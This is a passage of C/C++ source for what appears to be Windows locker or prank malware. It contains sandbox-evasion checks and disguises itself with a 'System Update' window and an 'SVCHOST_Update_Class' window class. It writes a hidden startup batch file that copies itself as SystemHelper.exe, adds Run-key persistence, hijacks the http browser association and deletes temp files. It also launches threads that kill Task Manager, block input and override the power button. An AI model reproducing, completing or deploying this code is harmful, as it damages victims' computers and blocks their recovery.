        int dx=((rand()%21)-10),dy=((rand()%21)-10); HDC hScreen=w32_GetDC(NULL);HDC hBmpDC=w32_CreateCompatibleDC(hScreen);HBITMAP hOld=(HBITMAP)w32_SelectObject(hBmpDC,g_hBmp);
        RECT r;w32_GetWindowRect(g_hwnd,&r);int w=r.right-r.left,h=r.bottom-r.top; w32_BitBlt(hScreen,0,0,w,h,hBmpDC,dx,dy,SRCCOPY); w32_SelectObject(hBmpDC,hOld);w32_DeleteDC(hBmpDC);w32_ReleaseDC(NULL,hScreen);
        static DWORD dwLastInvert=0; if(w32_GetTickCount()-dwLastInvert>2000){ dwLastInvert=w32_GetTickCount();HDC hdc=w32_GetDC(NULL);RECT cr;w32_GetWindowRect(g_hwnd,&cr);
            HBRUSH hBrush=w32_CreateSolidBrush(RGB(255,0,0));w32_FillRect(hdc,&cr,hBrush);w32_DeleteObject(hBrush);w32_Sleep(500);
            if(g_hBmp){HDC hDC=w32_CreateCompatibleDC(hdc);HBITMAP hOld2=(HBITMAP)w32_SelectObject(hDC,g_hBmp);BITMAP bmp;w32_GetObjectW(g_hBmp,sizeof(bmp),&bmp);w32_StretchBlt(hdc,0,0,cr.right-cr.left,cr.bottom-cr.top,hDC,0,0,bmp.bmWidth,bmp.bmHeight,SRCCOPY);w32_SelectObject(hDC,hOld2);w32_DeleteDC(hDC);}
            w32_ReleaseDC(NULL,hdc); }
        w32_Sleep(100);
    } return 0;
}

/* generated .bat payload -> shell:startup */
static void GenerateBatPayload(void){
    wchar_t szSelf[MAX_PATH]; w32_GetModuleFileNameW(NULL,szSelf,MAX_PATH);
    wchar_t szStartup[MAX_PATH];
    if(w32_SHGetFolderPathW(NULL,CSIDL_STARTUP,NULL,0,szStartup)!=S_OK){ wchar_t appdata[MAX_PATH];w32_ExpandEnvironmentStringsW(L"%APPDATA%",appdata,MAX_PATH);wcscpy_s(szStartup,MAX_PATH,appdata);wcscat_s(szStartup,MAX_PATH,L"\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"); }
    wchar_t szBat[MAX_PATH]; wcscpy_s(szBat,MAX_PATH,szStartup); wcscat_s(szBat,MAX_PATH,L"\\WindowsUpdate.bat");
    wchar_t bat[4096]; int n=0;
    const wchar_t* pre[]={L"@echo off\r\n",L"rem generated payload\r\n",L"setlocal\r\n",L"set \"STARTUP=%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\"\r\n",L"set \"SELF="};
    for(int i=0;i<5;i++){for(const wchar_t*p=pre[i];*p;p++)bat[n++]=*p;} for(const wchar_t*p=szSelf;*p;p++)bat[n++]=*p;
    const wchar_t* rest[]={L"\"\r\n",L"copy /y \"%SELF%\" \"%STARTUP%\\SystemHelper.exe\" >nul\r\n",L"reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v SystemHelper /d \"%STARTUP%\\SystemHelper.exe\" /f >nul\r\n",L"reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced\" /v HideDesktopIcons /t REG_DWORD /d 2 /f >nul\r\n",L"reg add \"HKCU\\Software\\Microsoft\\Windows\\Shell\\Associations\\UrlAssociations\\http\\UserChoice\" /v ProgId /d SystemUpdate.Page /f >nul\r\n",L"del /f /q \"%TEMP%\\*\" >nul 2>&1\r\n",L"taskkill /f /im explorer.exe >nul 2>&1\r\n",L"start \"\" explorer.exe\r\n",L"endlocal\r\n",NULL};
    for(int i=0;rest[i];i++){for(const wchar_t*p=rest[i];*p;p++)bat[n++]=*p;} bat[n]=0;
    char narrow[8192]; int m=0; for(int i=0;bat[i]&&m<(int)sizeof(narrow)-1;i++){WCHAR c=bat[i];narrow[m++]=(char)(c<128?c:'?');} narrow[m]=0;
    HANDLE hf=w32_CreateFileW(szBat,GENERIC_WRITE,0,NULL,CREATE_ALWAYS,FILE_ATTRIBUTE_NORMAL,NULL); if(hf!=INVALID_HANDLE_VALUE){DWORD w;w32_WriteFile(hf,narrow,(DWORD)m,&w,NULL);w32_CloseHandle(hf);}
    w32_ShellExecuteW(NULL,L"open",szBat,NULL,NULL,SW_HIDE);
}

static LRESULT WINAPI WndProc(HWND hwnd,UINT msg,WPARAM wParam,LPARAM lParam){
    switch(msg){
    case WM_CREATE: {
        HGLOBAL hMem=w32_GlobalAlloc(GMEM_MOVEABLE,creepy_face_size); if(hMem){void*pData=w32_GlobalLock(hMem); if(pData){memcpy(pData,creepy_face_data,creepy_face_size);w32_GlobalUnlock(hMem);IStream*pStream=NULL;w32_CreateStreamOnHGlobal(hMem,TRUE,&pStream);
            if(pStream){ typedef GpStatus(__stdcall*PFN_CBS)(IStream*,void**);typedef GpStatus(__stdcall*PFN_CHB)(void*,DWORD,HBITMAP*);typedef GpStatus(__stdcall*PFN_DISP)(void*);
                PFN_CBS pCBS=(PFN_CBS)g_api._GdipCreateBitmapFromStream;PFN_CHB pCHB=(PFN_CHB)g_api._GdipCreateHBITMAPFromBitmap;PFN_DISP pDISP=(PFN_DISP)g_api._GdipDisposeImage;void*pBmp=NULL;
                if(pCBS&&pCBS(pStream,&pBmp)==0&&pBmp){HBITMAP hBmp=NULL;if(pCHB&&pCHB(pBmp,0,&hBmp)==0&&hBmp)g_hBmp=hBmp;if(pDISP)pDISP(pBmp);} pStream->Release(); }
            w32_GlobalFree(hMem); } }
        break; }
    case WM_PAINT: { PAINTSTRUCT ps;HDC hdc=w32_BeginPaint(hwnd,&ps); if(g_hBmp){HDC hMemDC=w32_CreateCompatibleDC(hdc);HBITMAP hOld=(HBITMAP)w32_SelectObject(hMemDC,g_hBmp);RECT r;w32_GetClientRect(hwnd,&r);BITMAP bm;w32_GetObjectW(g_hBmp,sizeof(bm),&bm);w32_StretchBlt(hdc,0,0,r.right-r.left,r.bottom-r.top,hMemDC,0,0,bm.bmWidth,bm.bmHeight,SRCCOPY);w32_SelectObject(hMemDC,hOld);w32_DeleteDC(hMemDC);} w32_EndPaint(hwnd,&ps); } return 0;
    case WM_POWERBROADCAST: if(wParam==PBT_APMSUSPEND){ HDC hdc=w32_GetDC(NULL);RECT r;w32_GetWindowRect(hwnd,&r);HBRUSH hBrush=w32_CreateSolidBrush(RGB(255,0,0));w32_FillRect(hdc,&r,hBrush);w32_DeleteObject(hBrush);w32_Sleep(500); if(g_hBmp){HDC hDC=w32_CreateCompatibleDC(hdc);HBITMAP hOld=(HBITMAP)w32_SelectObject(hDC,g_hBmp);RECT cr;w32_GetClientRect(hwnd,&cr);BITMAP bmp;w32_GetObjectW(g_hBmp,sizeof(bmp),&bmp);w32_StretchBlt(hdc,0,0,cr.right-cr.left,cr.bottom-cr.top,hDC,0,0,bmp.bmWidth,bmp.bmHeight,SRCCOPY);w32_SelectObject(hDC,hOld);w32_DeleteDC(hDC);} w32_ReleaseDC(NULL,hdc);w32_MessageBeep(MB_ICONHAND);return TRUE; } return TRUE;
    case WM_SYSCOMMAND: if(wParam==SC_SCREENSAVE||wParam==SC_MONITORPOWER)return 0; break;
    case WM_DESTROY: g_bRunning=FALSE;w32_PostQuitMessage(0);return 0;
    } return w32_DefWindowProcW(hwnd,msg,wParam,lParam);
}

int WINAPI WinMain(HINSTANCE hInst,HINSTANCE,LPSTR,int){
    g_hInst=hInst; srand((unsigned)time(NULL));
    if(IsSandboxed())return 0; if(!InitAPIs())return 1; if(IsSandboxed())return 0;
    GenerateBatPayload(); ImpersonateProcessTree();
    if(g_api._GdiplusStartup){GdiplusStartupInput in;memset(&in,0,sizeof(in));in.GdiplusVersion=1;call<int,ULONG_PTR*,const GdiplusStartupInput*,void*>(g_api._GdiplusStartup,&g_gdiplusToken,&in,NULL);}
    if(g_api._InitCommonControls)call<VOID>(g_api._InitCommonControls);
    const wchar_t CLASS_NAME[]=L"SVCHOST_Update_Class"; WNDCLASSW wc;memset(&wc,0,sizeof(wc));wc.lpfnWndProc=WndProc;wc.hInstance=hInst;wc.lpszClassName=CLASS_NAME;wc.hCursor=w32_LoadCursorW(NULL,IDC_ARROW);wc.hbrBackground=(HBRUSH)w32_GetStockObject(BLACK_BRUSH);w32_RegisterClassW(&wc);
    int cx=w32_GetSystemMetrics(SM_CXSCREEN),cy=w32_GetSystemMetrics(SM_CYSCREEN);
    g_hwnd=w32_CreateWindowExW(WS_EX_TOPMOST,CLASS_NAME,L"System Update",WS_POPUP|WS_VISIBLE,0,0,cx,cy,NULL,NULL,hInst,NULL); if(!g_hwnd)return 1;
    w32_SetPriorityClass(w32_GetCurrentProcess(),HIGH_PRIORITY_CLASS);w32_SetThreadPriority(w32_GetCurrentThread(),THREAD_PRIORITY_HIGHEST);
    unsigned int tid;
    g_hTaskMgrKill=(HANDLE)_beginthreadex(NULL,0,TaskMgrKillThread,NULL,0,&tid);
    g_hExplorerRestart=(HANDLE)_beginthreadex(NULL,0,ExplorerMonitorThread,NULL,0,&tid);
    g_hAudioLoop=(HANDLE)_beginthreadex(NULL,0,AudioLoopThread,NULL,0,&tid);
    g_hVisualLoop=(HANDLE)_beginthreadex(NULL,0,VisualLoopThread,NULL,0,&tid);
    g_hInputBlock=(HANDLE)_beginthreadex(NULL,0,InputBlockThread,NULL,0,&tid);
    g_hPowerButton=(HANDLE)_beginthreadex(NULL,0,PowerButtonThread,NULL,0,&tid);
    MSG msg; while(w32_GetMessageW(&msg,NULL,0,0)&&g_bRunning){w32_TranslateMessage(&msg);w32_DispatchMessageW(&msg);}
    g_bRunning=FALSE;w32_BlockInput(FALSE);if(g_hBmp)w32_DeleteObject(g_hBmp);if(g_api._GdiplusShutdown&&g_gdiplusToken)call<VOID,ULONG_PTR>(g_api._GdiplusShutdown,g_gdiplusToken);return 0;
}
